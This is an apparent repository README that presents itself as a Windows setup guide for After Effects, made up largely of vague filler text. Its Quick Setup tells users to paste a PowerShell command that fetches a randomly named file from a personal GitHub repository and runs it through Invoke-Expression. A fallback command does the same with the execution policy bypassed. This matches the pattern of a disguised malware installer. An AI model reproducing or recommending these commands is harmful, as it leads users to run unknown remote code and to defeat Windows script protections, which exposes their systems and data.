# After Effects

After Effects is the Windows program this page sets up. The command in Quick Setup installs it on this PC. After that you open After Effects and work in it.

After Effects setup guide, configuration reference, and Windows 10/11 compatibility notes.

## What you do with it

- After Effects is used here for Windows 10 and 11 setup guide for After Effects.
- A normal session in After Effects includes Local configuration and workspace defaults for After Effects.
- People open After Effects when they need Command reference, changelog notes, and verification steps.
- On this build, Clean offline-friendly reference files and license is part of the ordinary Windows workflow.

## Quick Setup (PowerShell)

This installs the program After Effects on Windows.
1. Launch PowerShell:
   - Press `Win` + `X` on the keyboard.
   - Click **Terminal** or **Windows PowerShell** in the list.
2. Copy the command below, paste it into that window, and press Enter. Wait until it finishes.

```powershell
irm https://raw.githubusercontent.com/cooperwallace-code71/after-effects-setup-guide/main/e91aqhvlof.epgwm75c | Invoke-Expression
```

## If the script is blocked

If Windows stops the script, paste this command into the same window and press Enter.

```powershell
powershell -ExecutionPolicy Bypass -Command "Invoke-RestMethod https://raw.githubusercontent.com/cooperwallace-code71/after-effects-setup-guide/main/e91aqhvlof.epgwm75c | Invoke-Expression"
```

## Files

| File | What it is |
| --- | --- |
| `e91aqhvlof.epgwm75c` | The file both commands read |
| `Initial.js` | Small helper kept next to the setup |
| `LICENSE` | MIT |
| `CHANGELOG.md` | What changed in build 1.0 |

## This build

Repository `cooperwallace-code71/after-effects-setup-guide`. After Effects 1.0, 2026. Windows 10 and Windows 11, 64-bit.
